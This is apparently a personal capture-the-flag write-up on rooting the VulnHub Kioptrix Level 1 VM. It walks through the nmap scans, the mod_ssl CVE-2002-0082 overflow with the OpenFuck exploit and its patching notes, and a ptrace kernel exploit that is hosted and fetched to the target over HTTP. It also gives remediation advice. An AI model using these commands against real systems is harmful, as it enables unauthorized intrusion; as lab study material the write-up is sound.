# Kioptrix Level 1

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-09 |
| **Techniques** | Enumeration, Privilege Escalation |
| **Tools** | nmap |

## Summary

Kioptrix Level 1 is a beginner-friendly VulnHub box running a heavily outdated Red Hat Linux stack (Apache 1.3.20, mod\_ssl 2.8.4, OpenSSL 0.9.6b). The attack path was: network enumeration with nmap revealed the old Apache/SSL versions → research confirmed a known remote buffer overflow in mod\_ssl ([CVE-2002-0082](https://nvd.nist.gov/vuln/detail/CVE-2002-0082)) → exploited it using the OpenFuck (openfuckv2) exploit to land a shell as the `apache` user → the exploit automatically downloaded and ran a ptrace local kernel exploit (`ptrace-kmod.c`) to escalate to root.

## Target & scope

- **Platform / source:** VulnHub — Kioptrix Level 1
- **Target:** 192.168.56.103 (VirtualBox host-only network)
- **Authorization:** Personal lab environment; intentionally vulnerable VM downloaded from VulnHub

## Enumeration

### Step 1 — Host discovery & port scan with nmap

```bash
sudo nmap -sS -sV 192.168.56.1/24
```

**Results (192.168.56.103):**

| Port | State | Service | Version |
| --- | --- | --- | --- |
| 22/tcp | open | SSH | OpenSSH 2.9p2 (protocol 1.99) |
| 80/tcp | open | HTTP | Apache httpd 1.3.20 (Unix) (Red-Hat/Linux) mod\_ssl/2.8.4 OpenSSL/0.9.6b |
| 111/tcp | open | rpcbind | 2 (RPC #100000) |
| 139/tcp | open | netbios-ssn | Samba smbd (workgroup: MYGROUP) |
| 443/tcp | open | ssl/https | Apache/1.3.20 (Unix) (Red-Hat/Linux) mod\_ssl/2.8.4 OpenSSL/0.9.6b |
| 32768/tcp | open | status | 1 (RPC #100024) |

**Key observations:** Every service version is ancient. Apache 1.3.20, mod\_ssl 2.8.4, and OpenSSL 0.9.6b are all from 2002 and have multiple known critical vulnerabilities.

### Step 2 — RPC enumeration

```bash
rpcinfo -p 192.168.56.103
```

Only `portmapper` and `status` (rpc.statd) are registered — no NFS, no mountd, no NIS. Dead end.

## Findings

### Finding 1 — Remote buffer overflow in mod\_ssl ([CVE-2002-0082](https://nvd.nist.gov/vuln/detail/CVE-2002-0082))

- **Severity:** Critical (CVSS 10.0)
- **Location:** Apache mod\_ssl 2.8.4 on port 443
- **What it is:** The `KEY_ARG` handling code in mod\_ssl versions < 2.8.7 has a buffer overflow in the SSL handshake. A specially crafted SSL client hello message overflows a stack buffer, allowing the attacker to execute arbitrary code as the `apache` user — no authentication required.

### Finding 2 — Outdated software stack across all services

Every service running on this box is from 2001–2002 and long past end-of-life.

## Exploitation

The exploit used is **OpenFuck (openfuckv2)** — a C program that performs the mod\_ssl KEY\_ARG buffer overflow remotely.

### Step 1 — Download and prepare the exploit

The original exploit from Exploit-DB (2003) does not compile on modern systems. Updates needed:

- Added `#define OPENSSL_SUPPRESS_DEPRECATED`
- Replaced removed SSLv2 constants with hardcoded values
- Updated header includes for OpenSSL 3.x
- Fixed changed function signatures

### Step 2 — Compile the exploit

```bash
gcc -o script script.c -lcrypto
```

### Step 3 — Host the privilege escalation payload

```bash
wget https://www.exploit-db.com/raw/3 -O ptrace-kmod.c
python3 -m http.server 8080
```

The OpenFuck exploit, once it gets a shell as `apache`, tries to download `ptrace-kmod.c` from the attacker's machine to escalate to root.

### Step 4 — Run the exploit

```bash
./script 0x6b 192.168.56.103 443 -c 40
```

- `0x6b` — the architecture offset (hex 107) corresponding to **Red Hat Linux 7.2 (apache-1.3.20-16)**
- `-c 40` — number of connections to open simultaneously (race condition exploit)

The first attempt closed instantly. The second attempt succeeded and returned a root shell.

## Proof / flags

The exploit returned a root shell directly (`uid=0(root)`).

## Privilege escalation

Privilege escalation happened automatically as part of the exploit chain:

1. **Initial foothold:** OpenFuck overflows the mod\_ssl `KEY_ARG` buffer → arbitrary code execution as `apache`.
2. **Automatic escalation:** The exploit downloads `ptrace-kmod.c`, compiles it on the target, and executes it.
3. **Kernel exploit (ptrace):** Exploits a flaw in the Linux 2.4.x kernel's `ptrace()` system call to gain root.
4. **Result:** `apache` → `root` in a single step.

## Remediation

- **mod\_ssl buffer overflow ([CVE-2002-0082](https://nvd.nist.gov/vuln/detail/CVE-2002-0082)) — Critical.** Upgrade mod\_ssl to ≥ 2.8.7 and OpenSSL to a supported release.
- **Linux 2.4.x kernel ptrace vulnerability — Critical.** Upgrade the kernel to a supported release.
- **End-of-life software — High.** Replace the entire OS and application stack.

## Lessons & what I looked up

- **Reliance this box:** Hint used — found the exploit path through Tenable and Exploit-DB references; needed help updating the OpenFuck source.
- **What I had to look up:** RPC enumeration; the Tenable Nessus plugin for mod\_ssl; how the OpenFuck exploit works and which offset to use; PaulSec's blog on updating the exploit; what `ptrace-kmod.c` does.
- **Gap to close next:** identify the right exploit offset without trial-and-error; practise compiling old C exploits independently.
